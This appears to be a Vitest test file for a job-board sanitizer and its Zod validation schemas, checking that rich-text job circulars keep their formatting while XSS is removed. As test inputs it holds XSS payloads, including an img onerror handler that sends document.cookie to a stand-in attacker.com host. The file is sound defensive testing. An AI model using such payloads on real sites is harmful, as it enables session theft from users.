import { describe, it, expect } from 'vitest';
import { sanitizeRichText, stripHtml } from '../src/utils/sanitize';
import { createJobSchema, updateJobSchema } from '../src/validations/job.schema';

describe('Rich Text Sanitization & XSS Engine', () => {
  describe('sanitizeRichText', () => {
    it('returns empty string for null, undefined, or empty input', () => {
      expect(sanitizeRichText(null)).toBe('');
      expect(sanitizeRichText(undefined)).toBe('');
      expect(sanitizeRichText('')).toBe('');
      expect(sanitizeRichText('   ')).toBe('');
    });

    it('strips <script> tags and malicious inline code', () => {
      const malicious = '<p>Regular text</p><script>alert("XSS vulnerability")</script>';
      const cleaned = sanitizeRichText(malicious);
      expect(cleaned).not.toContain('<script>');
      expect(cleaned).not.toContain('alert');
      expect(cleaned).toContain('<p>Regular text</p>');
    });

    it('strips inline event handlers (onerror, onload, onclick, onmouseover)', () => {
      const malicious = '<img src="invalid.jpg" onerror="fetch(\'https://attacker.com/steal?cookie=\' + document.cookie)">' +
                        '<div onmouseover="alert(1)">Hover me</div>';
      const cleaned = sanitizeRichText(malicious);
      expect(cleaned).not.toContain('onerror');
      expect(cleaned).not.toContain('onmouseover');
      expect(cleaned).not.toContain('attacker.com');
      expect(cleaned).not.toContain('<img>');
      expect(cleaned).toContain('Hover me');
    });

    it('strips <iframe>, <object>, <embed>, and <style> elements', () => {
      const malicious = '<iframe src="https://phishing-site.com"></iframe>' +
                        '<object data="exploit.swf"></object>' +
                        '<style>body { display: none; }</style>' +
                        '<p>Legitimate job announcement</p>';
      const cleaned = sanitizeRichText(malicious);
      expect(cleaned).not.toContain('<iframe');
      expect(cleaned).not.toContain('<object');
      expect(cleaned).not.toContain('<style');
      expect(cleaned).toContain('<p>Legitimate job announcement</p>');
    });

    it('disallows dangerous URI schemes like javascript: and data:', () => {
      const malicious = '<a href="javascript:alert(\'pwned\')">Click here for job</a>' +
                        '<a href="data:text/html,<script>alert(1)</script>">Details</a>';
      const cleaned = sanitizeRichText(malicious);
      expect(cleaned).not.toContain('javascript:');
      expect(cleaned).not.toContain('data:text/html');
      expect(cleaned).not.toContain('href=');
      expect(cleaned).toContain('Click here for job');
    });

    it('allows safe URI schemes (http, https, mailto, tel) and enforces target="_blank" and rel="noopener noreferrer nofollow"', () => {
      const input = '<a href="https://example.gov.bd/circular" title="Official Circular">Apply Online</a> ' +
                    '<a href="mailto:hr@organization.org">Email HR</a> ' +
                    '<a href="tel:+8801700000000">Helpline</a>';
      const cleaned = sanitizeRichText(input);

      expect(cleaned).toContain('href="https://example.gov.bd/circular"');
      expect(cleaned).toContain('target="_blank"');
      expect(cleaned).toContain('rel="noopener noreferrer nofollow"');
      expect(cleaned).toContain('href="mailto:hr@organization.org"');
      expect(cleaned).toContain('href="tel:+8801700000000"');
    });

    it('preserves rich formatting typography tags and structure', () => {
      const richContent = `
        <h1>Circular 2026</h1>
        <h2>Department of Statistics</h2>
        <p>We are hiring a <strong>Senior Engineer</strong> with <em>5+ years</em> experience.</p>
        <p>Requirements include <u>PostgreSQL</u>, <del>PHP</del>, and <code>TypeScript</code>.</p>
        <blockquote>Please verify your certificate before applying.</blockquote>
        <hr />
        <ul>
          <li>Full-time position</li>
          <li>Location: Dhaka</li>
        </ul>
      `;
      const cleaned = sanitizeRichText(richContent);

      expect(cleaned).toContain('<h1>Circular 2026</h1>');
      expect(cleaned).toContain('<h2>Department of Statistics</h2>');
      expect(cleaned).toContain('<strong>Senior Engineer</strong>');
      expect(cleaned).toContain('<em>5+ years</em>');
      expect(cleaned).toContain('<u>PostgreSQL</u>');
      expect(cleaned).toContain('<del>PHP</del>');
      expect(cleaned).toContain('<code>TypeScript</code>');
      expect(cleaned).toContain('<blockquote>Please verify your certificate before applying.</blockquote>');
      expect(cleaned).toContain('<hr />');
      expect(cleaned).toContain('<ul>');
      expect(cleaned).toContain('<li>Full-time position</li>');
    });

    it('preserves tabular data with table, thead, tbody, tr, th, and td attributes', () => {
      const tableHtml = `
        <table border="1" cellpadding="4" cellspacing="0">
          <thead>
            <tr>
              <th colspan="2">Post Details</th>
              <th>Pay Grade</th>
            </tr>
          </thead>
          <tbody>
            <tr>
              <td rowspan="1">Assistant Director</td>
              <td>05 Vacancies</td>
              <td>Grade 9 (৳22,000 - ৳53,060)</td>
            </tr>
          </tbody>
        </table>
      `;
      const cleaned = sanitizeRichText(tableHtml);

      expect(cleaned).toContain('<table');
      expect(cleaned).toContain('<thead>');
      expect(cleaned).toContain('<th colspan="2">Post Details</th>');
      expect(cleaned).toContain('<tbody>');
      expect(cleaned).toContain('<td rowspan="1">Assistant Director</td>');
      expect(cleaned).toContain('<td>05 Vacancies</td>');
      expect(cleaned).toContain('<td>Grade 9 (৳22,000 - ৳53,060)</td>');
    });

    it('preserves Bengali (Bangla) Unicode content without corruption', () => {
      const banglaContent = `
        <h3>বাংলাদেশ সরকারি কর্ম কমিশন</h3>
        <p>পদের নাম: <strong>সহকারী প্রোগ্রামার</strong></p>
        <ul>
          <li>বয়সসীমা: ১৮ থেকে ৩২ বছর</li>
          <li>শিক্ষাগত যোগ্যতা: সিএসই বা আইসিটিতে ন্যূনতম দ্বিতীয় শ্রেণী বা সমমানের সিজিপিএ</li>
        </ul>
      `;
      const cleaned = sanitizeRichText(banglaContent);

      expect(cleaned).toContain('বাংলাদেশ সরকারি কর্ম কমিশন');
      expect(cleaned).toContain('সহকারী প্রোগ্রামার');
      expect(cleaned).toContain('বয়সসীমা: ১৮ থেকে ৩২ বছর');
    });

    it('strips invisible ASCII control characters', () => {
      const textWithNullByte = '<p>Secure\u0000Text\u0007Here</p>';
      const cleaned = sanitizeRichText(textWithNullByte);
      expect(cleaned).toBe('<p>SecureTextHere</p>');
    });

    it('enforces maximum character length bounding on input', () => {
      const longInput = '<p>' + 'A'.repeat(200) + '</p>';
      const cleaned = sanitizeRichText(longInput, 30);
      expect(cleaned).not.toContain('A'.repeat(50));
      expect(stripHtml(cleaned).length).toBeLessThanOrEqual(30);
    });
  });

  describe('stripHtml', () => {
    it('returns empty string for null, undefined, or empty input', () => {
      expect(stripHtml(null)).toBe('');
      expect(stripHtml(undefined)).toBe('');
      expect(stripHtml('')).toBe('');
    });

    it('strips all HTML tags and collapses spaces into clean text for search indexing', () => {
      const html = '<h1>Job Opening</h1>\n<p>Looking for a <strong>Full-Stack Developer</strong> in <em>Dhaka</em>.</p>';
      const plainText = stripHtml(html);
      expect(plainText).toBe('Job Opening Looking for a Full-Stack Developer in Dhaka.');
    });

    it('prevents HTML tags from causing false-positive keyword matches', () => {
      const html = '<div class="header"><span>Senior Analyst</span></div>';
      const plainText = stripHtml(html);
      expect(plainText).toBe('Senior Analyst');
      expect(plainText).not.toContain('div');
      expect(plainText).not.toContain('span');
      expect(plainText).not.toContain('class');
    });
  });

  describe('Zod Schema Integration (Job Validation)', () => {
    const validJobPayload = {
      title: 'Senior Software Engineer',
      organizationId: '123e4567-e89b-12d3-a456-426614174000',
      description: '<h2>Job Overview</h2><p>This is a legitimate job overview description.</p>',
      deadline: '2026-12-31T23:59:59.000Z',
      categoryIds: ['123e4567-e89b-12d3-a456-426614174001'],
      educationLevelIds: ['123e4567-e89b-12d3-a456-426614174002'],
      locationIds: ['123e4567-e89b-12d3-a456-426614174003'],
    };

    it('passes and sanitizes rich text in createJobSchema', () => {
      const payload = {
        body: {
          ...validJobPayload,
          description: '<p>Valid description here for the candidate.</p><script>alert("hacked")</script>',
          requirements: '<ul><li>3+ years TypeScript</li></ul>',
          responsibilities: '<p>Build microservices and <b>REST APIs</b></p>',
        },
      };

      const result = createJobSchema.safeParse(payload);
      expect(result.success).toBe(true);

      if (result.success) {
        expect(result.data.body.description).toContain('<p>Valid description here for the candidate.</p>');
        expect(result.data.body.description).not.toContain('<script>');
        expect(result.data.body.requirements).toBe('<ul><li>3+ years TypeScript</li></ul>');
        expect(result.data.body.responsibilities).toBe('<p>Build microservices and <b>REST APIs</b></p>');
      }
    });

    it('rejects createJobSchema if description after sanitization is less than 10 characters', () => {
      const payload = {
        body: {
          ...validJobPayload,
          // 29 characters before sanitizing, but 0 characters after script tag removal
          description: '<script>alert("hack")</script>',
        },
      };

      const result = createJobSchema.safeParse(payload);
      expect(result.success).toBe(false);
      if (!result.success) {
        const errorIssues = result.error.issues;
        expect(errorIssues.some((issue) => issue.message.includes('Content after sanitization must be at least 10 characters long'))).toBe(true);
      }
    });

    it('passes and sanitizes rich text in updateJobSchema', () => {
      const payload = {
        params: {
          id: '123e4567-e89b-12d3-a456-426614174000',
        },
        body: {
          description: '<h3>Updated Section</h3><p>New requirements and responsibilities updated.</p>',
          requirements: '<ul><li>Master in CS</li></ul>',
        },
      };

      const result = updateJobSchema.safeParse(payload);
      expect(result.success).toBe(true);
      if (result.success) {
        expect(result.data.body.description).toContain('<h3>Updated Section</h3>');
        expect(result.data.body.requirements).toContain('<li>Master in CS</li>');
      }
    });

    it('rejects updateJobSchema if updated description after sanitization is less than 10 characters', () => {
      const payload = {
        params: {
          id: '123e4567-e89b-12d3-a456-426614174000',
        },
        body: {
          description: '<script>alert("hack")</script>',
        },
      };

      const result = updateJobSchema.safeParse(payload);
      expect(result.success).toBe(false);
      if (!result.success) {
        const errorIssues = result.error.issues;
        expect(errorIssues.some((issue) => issue.message.includes('Content after sanitization must be at least 10 characters long'))).toBe(true);
      }
    });
  });
});
